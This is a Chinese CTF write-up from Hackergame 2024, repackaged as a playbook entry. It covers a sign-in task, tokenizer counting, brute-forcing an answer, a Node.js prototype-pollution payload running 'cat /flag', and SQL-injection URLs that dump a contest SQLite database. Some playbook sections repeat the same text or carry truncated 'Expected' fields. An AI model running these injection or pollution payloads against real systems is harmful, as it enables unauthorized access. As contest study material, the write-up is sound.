# Y1yan's Hackergame 2024 个人题解

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFC01F9D3F3C05E3`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Y1yan/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Y1yan/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

本文同时发布于 我的博客，欢迎到我的博客进行IP1的加（ 好玩喵，下次还来玩喵\~ 另外，多图预警喵（

## Concept

本文同时发布于 我的博客，欢迎到我的博客进行IP1的加（ 好玩喵，下次还来玩喵\~ 另外，多图预警喵（

## Objective

Reproduce the documented solution for Y1yan's Hackergame 2024 个人题解 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. 签到
- 正确但错误的做法
- 错误但正确的解法
- 比大小王

## Tools

python, pwntools, file, git

## Phases

### analysis: 1. 签到

这道题要求输入多个语言的启动，具体内容已经在 placeholder 中给出了。因此这里直接使用js脚本取出来再填进去。 （话说好几种语言都是不同的冒号，处理起来麻烦了一些）

```javascript
a=document.getElementsByClassName("input-box");
console.log(a[1]);
a = Array.from(a);
a.forEach((e)=>{
    b = e.getAttribute("placeholder").split(': ');
    b = b[b.length-1];
    b = b.split('；');
    b = b[b.length-1];
    b = b.split('：');
    b = b[b.length-1];
    b = b.split('：');
    b = b[b.length-1];
    b = b.split('：');
    b = b[b.length-1];
    b = b.split('：');
    b = b[b.length-1];
    console.log(b);
    e.value = b;
});
```

### analysis: 正确但错误的做法

搜索 Llama 的 github 仓库，可以找到 这个 Llama 的仓库 。~~点进去就可以下载到 Llama 3 的模型了~~。 但直接 clone 还是有 tokenizer 的。于是写改一改下面的代码： 可惜得出的结果并不正确，我也不知道为什么（

```python
# 上面是原封不动的 llama-models-main/models/llama3/api/tokenizer.py

doctext = '''
这里是网页的 html 源代码
'''

if __name__ == '__main__':
    tk = Tokenizer(model_path='./tokenizer.model')
    # 不懂 bos 和 eos 是干什么的，就都试一遍（
    res = tk.encode(s=doctext, bos=False, eos=False)
    print(len(res))
    res = tk.encode(s=doctext, bos=False, eos=True)
    print(len(res))
    res = tk.encode(s=doctext, bos=True, eos=False)
    print(len(res))
    res = tk.encode(s=doctext, bos=True, eos=True)
    print(len(res))
```

### analysis: 错误但正确的解法

直接爆破，反正结果应该不会和 1900 差太多：

```python
import requests
import datetime
import time

num = 1700
while True:
    time.sleep(1)
    url = 'http://{target_ip}:13030/'
    cookies = {'session': ''}
    data = {
        "q1": "3A204",
        "q2": "2682",
        "q3": "程序员的自我修养",
        "q4": "336",
        "q5": "6e90b6",
        "q6": str(num)
    }
    response = requests.post(url, data=data, cookies=cookies)
    #print(response.text)
    if "达到 100 分获取第二个 flag" in response.text:
        print(str(num), "❌")
    else:
        print(str(num), "✅")
        break
    num += 1
    if num > 2000:
        break
```

### analysis: 比大小王

直接 F12 看源码，能看到题目的运行逻辑。 然后写出脚本： 注意不要在倒计时还没开始的时候就按回车，否则就会时间穿越（

```javascript
submit(state.values.map((arr)=> arr[0] > arr[1] ? '>' : '<'));
```

### analysis: Node.js is Web Scale

又是一道利用到搜索引擎的题（ 在 Javascript 中，存在着 proto 这个东西。在 Javascript 的对象中去根据 key 取值的时候，如果这个对象自身没有这个 key，就会尝试去父类中去找。而一个对象的 proto 就是这个对象的父类。 因此这道题可以直接构造

```javascript
store.__proto__.xxx = 'cat /flag';
```

### analysis: Node.js is Web Scale (command 2)

又是一道利用到搜索引擎的题（ 在 Javascript 中，存在着 proto 这个东西。在 Javascript 的对象中去根据 key 取值的时候，如果这个对象自身没有这个 key，就会尝试去父类中去找。而一个对象的 proto 就是这个对象的父类。 因此这道题可以直接构造

```bash
/execute?cmd=xxx
```

### analysis: 千里挑一

从这道题的小题目可以看出，flag 应该就藏在这么多对话记录的其中一个里。因此直接写一个脚本扫一遍就可以了。

```python
import requests
import re
import time

url = 'https://chal01-kpqsf2ts.hack-challenge.lug.ustc.edu.cn:8443/list'
cookies = {
    '_ga':'GA1.1.70803825.1729666822',
    '_ga_R7BPZT6779':'GS1.1.1730533581.4.1.1730535251.58.0.654533782',
    'session': ''
}
response = requests.get(url, cookies=cookies)

pat_geturls = re.compile(r'')

urls = pat_geturls.findall(response.text)

cnt = 0
for cid in urls:
    url = 'https://chal01-kpqsf2ts.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id='+cid
    data = {'conversation_id': cid}
    response = requests.get(url, cookies=cookies)
    if "flag" in response.text:
        print(response.text)
        print(str(cnt), "✅")
        break
    else:
        print(str(cnt), "❌")
    time.sleep(0.5)
    cnt += 1
```

### analysis: 窥视未知

这里就得看看源码了。从源码来看，这应该是一道 sql 注入题。我是从 这个网址 来学着注入的。 先获随便点一个聊天记录，燃火获取表的相关信息： 得出： 得知表中有一个 shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=8b8678d1-55ef-4132-b511-bb69ae29e779%27%20union%20select%201,group_concat(contents)%20from%20messages%20-- 然后直接 Ctrl+F 然后这时才想起来这道题在有flag 的页面前面加了一大堆换行（ 用这个方法也是可以直接拿到 2 个 flag 的。

Documented artifact:
https://chal01-wext3czh.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=8b8678d1-55ef-4132-b511-bb69ae29e779%27%20union%20select%201,sql%20from%20sqlite_master%20where%20type=%27table%27--

**Expected:** shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.

### analysis: 窥视未知 (command 2)

这里就得看看源码了。从源码来看，这应该是一道 sql 注入题。我是从 这个网址 来学着注入的。 先获随便点一个聊天记录，燃火获取表的相关信息： 得出： 得知表中有一个 shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=8b8678d1-55ef-4132-b511-bb69ae29e779%27%20union%20select%201,group_concat(contents)%20from%20messages%20-- 然后直接 Ctrl+F 然后这时才想起来这道题在有flag 的页面前面加了一大堆换行（ 用这个方法也是可以直接拿到 2 个 flag 的。

Documented artifact:
CREATE TABLE messages (id text primary key, title text, contents text, shown boolean)

**Expected:** shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.

### analysis: 窥视未知 (command 3)

这里就得看看源码了。从源码来看，这应该是一道 sql 注入题。我是从 这个网址 来学着注入的。 先获随便点一个聊天记录，燃火获取表的相关信息： 得出： 得知表中有一个 shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=8b8678d1-55ef-4132-b511-bb69ae29e779%27%20union%20select%201,group_concat(contents)%20from%20messages%20-- 然后直接 Ctrl+F 然后这时才想起来这道题在有flag 的页面前面加了一大堆换行（ 用这个方法也是可以直接拿到 2 个 flag 的。

Documented artifact:
https://chal01-wext3czh.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=8b8678d1-55ef-4132-b511-bb69ae29e779%27%20union%20select%201,id%20from%20messages%20where%20shown%20=%20false--

**Expected:** shown 项，那自然是要查查它等于 false 时的内容了 得到结果 点进去： 我当时的第一反应是：我尼玛玩我呢，这就是你的 shown=false ？ 于是怒而直接把数据库里的东西全输出出来： https://chal01-wext3czh.

### analysis: Easy

第一问要求输出一个正则表达式，匹配出可以被 16 整除的数字。因为一个数除 4 的余数只跟其最后 4 位有关，因此不难穷举出所有情况。（脚本没了，只剩下这个字符串）： 虽然这个正则没有考虑到 n \< 10000 的情况，但生成数字的范围很大，即使是重复 40 次，出现一个小于 10000 的数的概率也是微乎其微的，因此可以直接使用。

```python
regex_string = r'(0|1|2|3|4|5|6|7|8|9)*(0000|0016|0032|0048|0064|0080|0096|0112|0128|0144|0160|0176|0192|0208|0224|0240|0256|0272|0288|0304|0320|0336|0352|0368|0384|0400|0416|0432|0448|0464|0480|0496|0512|0528|0544|0560|0576|0592|0608|0624|0640|0656|0672|0688|0704|0720|0736|0752|0768|0784|0800|0816|0832|0848|0864|0880|0896|0912|0928|0944|0960|0976|0992|1008|1024|1040|1056|1072|1088|1104|1120|1136|1152|1168|1184|1200|1216|1232|1248|1264|1280|1296|1312|1328|1344|1360|1376|1392|1408|1424|1440|1456|1472|1488|1504|1520|1536|1552|1568|1584|1600|1616|1632|1648|1664|1680|1696|1712|1728|1744|1760|1776|1792|1808|1824|1840|1856|1872|1888|1904|1920|1936|1952|1968|1984|2000|2016|2032|2048|2064|2080|2096|2112|2128|2144|2160|2176|2192|2208|2224|2240|2256|2272|2288|2304|2320|2336|2352|2368|2384|2400|2416|2432|2448|2464|2480|2496|2512|2528|2544|2560|2576|2592|2608|2624|2640|2656|2672|2688|2704|2720|2736|2752|2768|2784|2800|2816|2832|2848|2864|2880|2896|2912|2928|2944|2960|2976|2992|3008|3024|3040|3056|3072|3088|3104|3120|3136|3152|3168|3184|3200|3216|3232|3248|3264|3280|3296|3312|3328|3344|3360|3376|3392|3408|3424|3440|3456|3472|3488|3504|3520|3536|3552|3568|3584|3600|3616|3632|3648|3664|3680|3696|3712|3728|3744|3760|3776|3792|3808|3824|3840|3856|3872|3888|3904|3920|3936|3952|3968|3984|4000|4016|4032|4048|4064|4080|4096|4112|4128|4144|4160|4176|4192|4208|4224|4240|4256|4272|4288|4304|4320|4336|4352|4368|4384|4400|4416|4432|4448|4464|4480|4496|4512|4528|4544|4560|4576|4592|4608|4624|4640|4656|4672|4688|4704|4720|4736|4752|4768|4784|4800|4816|4832|4848|4864|4880|4896|4912|4928|4944|4960|4976|4992|5008|5024|5040|5056|5072|5088|5104|5120|5136|5152|5168|5184|5200|5216|5232|5248|5264|5280|5296|5312|5328|5344|5360|5376|5392|5408|5424|5440|5456|5472|5488|5504|5520|5536|5552|5568|5584|5600|5616|5632|5648|5664|5680|5696|5712|5728|5744|5760|5776|5792|5808|5824|5840|5856|5872|5888|5904|5920|5936|5952|5968|5984|6000|6016|6032|6048|6064|6080|6096|6112|6128|6144|6160|6176|6192|6208|6224|6240|6256|6272|6288|6304|6320|6336|6352|6368|6384|6400|6416|6432|6448|6464|6480|6496|6512|6528|6544|6560|6576|6592|6608|6624|6640|6656|6672|6688|6704|6720|6736|6752|6768|6784|6800|6816|6832|6848|6864|6880|6896|6912|6928|6944|6960|6976|6992|7008|7024|7040|7056|7072|7088|7104|7120|7136|7152|7168|7184|7200|7216|7232|7248|7264|7280|7296|7312|7328|7344|7360|7376|7392|7408|7424|7440|7456|7472|7488|7504|7520|7536|7552|7568|7584|7600|7616|7632|7648|7664|7680|7696|7712|7728|7744|7760|7776|7792|7808|7824|7840|7856|7872|7888|7904|7920|7936|7952|7968|7984|8000|8016|8032|8048|8064|8080|8096|8112|8128|8144|8160|8176|8192|8208|8224|8240|8256|8272|8288|8304|8320|8336|8352|8368|8384|8400|8416|8432|8448|8464|8480|8496|8512|8528|8544|8560|8576|8592|8608|8624|8640|8656|8672|8688|8704|8720|8736|8752|8768|8784|8800|8816|8832|8848|8864|8880|8896|8912|8928|8944|8960|8976|8992|9008|9024|9040|9056|9072|9088|9104|9120|9136|9152|9168|9184|9200|9216|9232|9248|9264|9280|9296|9312|9328|9344|9360|9376|9392|9408|9424|9440|9456|9472|9488|9504|9520|9536|9552|9568|9584|9600|9616|9632|9648|9664|9680|9696|9712|9728|9744|9760|9776|9792|9808|9824|9840|9856|9872|9888|9904|9920|9936|9952|9968|9984)'
```

### analysis: Medium

这道题也是搜了一些资料，发现了正则表达式和有限状态机的互转。具体原理已经有很多其他大佬的 WP 写过了，这里就只放一段我当时写的脚本吧，可以求任意数字是否可以被整除的正则表达式。

```python
ADDITION_CHARACTER = '|'

def genemat(n):
    m = matrix = [['' for _ in range(n)] for _ in range(n)]
    for i in range(n):
        t = i * (n//2+1) % n
        m[i][t] = '0'
        m[(i+1)%n][t] = '1'
    return m

def mul(a, b):
    if a != '' and b != '':
        return a + b
    elif a != '' and b == '':
        return a
    elif a == '' and b != '':
        return ''
    else:
        return ''

def add(a, b):
    if a != '' and b != '':
        return '(' + a + ADDITION_CHARACTER + b + ')'
    elif a != '' and b == '':
        return a
    elif a == '' and b != '':
        return b
    else:
        return ''

N = 13
m = genemat(N)

for k in range(N-1, 0, -1):
    if(m[k][k] != ''):
        for i in range(k):
            m[k][i] = mul(m[k][i], '('+m[k][k]+')*')
        m[k][k] = ''
        
    for i in range(k):
        if(m[i][k] != ''):
            for j in range(k):
                m[i][j] = add(m[i][j], mul(m[k][j], m[i][k]))
        m[i][k] = ''
print(m[0][0])
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Y1yan/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Y1yan/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
